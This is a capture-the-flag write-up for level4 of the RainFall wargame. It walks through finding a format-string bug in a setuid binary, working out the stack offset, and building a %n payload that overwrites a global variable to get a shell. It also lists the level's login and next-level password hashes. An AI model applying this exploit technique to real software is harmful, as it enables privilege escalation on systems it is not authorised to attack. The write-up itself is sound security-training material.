# level4

| | |
| --- | --- |
| login | `level4` / `b209ea91ad69ef36f2cf0fcbbc24c739fd10464cf545b20bea8572ebdc3c36fa` (level3's flag) |
| next pass (level5) | `0f99ba5e9c446258a69b290407a6c60859e9c2d25b26575cafc9ae6d75e9456a` |

Setuid binary owned by level5, and it's basically level3 again: it echoes your line, and a `%x`
shows it's a format string:

```bash
level4@RainFall:~$ echo '%x %x %x' | ./level4
b7ff26b0 bffffd14 b7fd0ff4
```

`n()` reads a line and passes it to `p()`, which does the work (see `source`):

```
8048450:  call printf              ; p() -> printf(s), s is our input
...
8048492:  cmp  eax,0x1025544       ; the global m must equal 0x1025544
8048497:  jne  ...
80484a0:  call system             ; system("/bin/sh")
```

Same shape as level3, two differences: the `printf` is one call deeper (inside `p()`), and the
target value isn't a small 64 anymore. `m` (at `0x8049810`) has to equal `0x1025544` =
**16930116**. Same `%n`, much bigger number to print.

## finding the offset

The extra `p()` frame moves where the buffer shows up, so re-count:

```bash
level4@RainFall:~$ python -c 'print "AAAA" + ".%x"*12' | ./level4
AAAA.b7ff26b0.bffffd14.b7fd0ff4.0.0.bffffcd8.804848d.bffffad0.200.b7fd1ac0.b7ff37d0.41414141
```

`41414141` is the 12th conversion, so `%12$n` targets our address.

## the write

`m`'s address up front, then print enough to reach 16930116 characters, then `%n`. The address
is 4 chars, so the field width is `16930116 - 4 = 16930112`:

```
[\x10\x98\x04\x08]  %16930112d   %12$n
 addr of m (4 ch)   +16930112 ch write 16930116 -> m
```

Yes, that really prints ~16 MB of padding. Piped straight in it works, but it dumps that whole
wall of spaces into the terminal with the flag buried somewhere in the middle (the `cat` writes
the flag unbuffered, so it lands mid-padding, not at the end):

```bash
level4@RainFall:~$ python /tmp/l4_exploit.py | ./level4
          [ ~16 MB of spaces, flag buried in the middle ]
```

To pull just the flag out, grep for the 64-hex hash:

```bash
level4@RainFall:~$ python /tmp/l4_exploit.py | ./level4 | grep -ao '[0-9a-f]\{64\}'
0f99ba5e9c446258a69b290407a6c60859e9c2d25b26575cafc9ae6d75e9456a
```

You could split the write into two `%hn` halves to keep each count under 65536, but 16 MB of
spaces is free and the eval clock isn't graded.
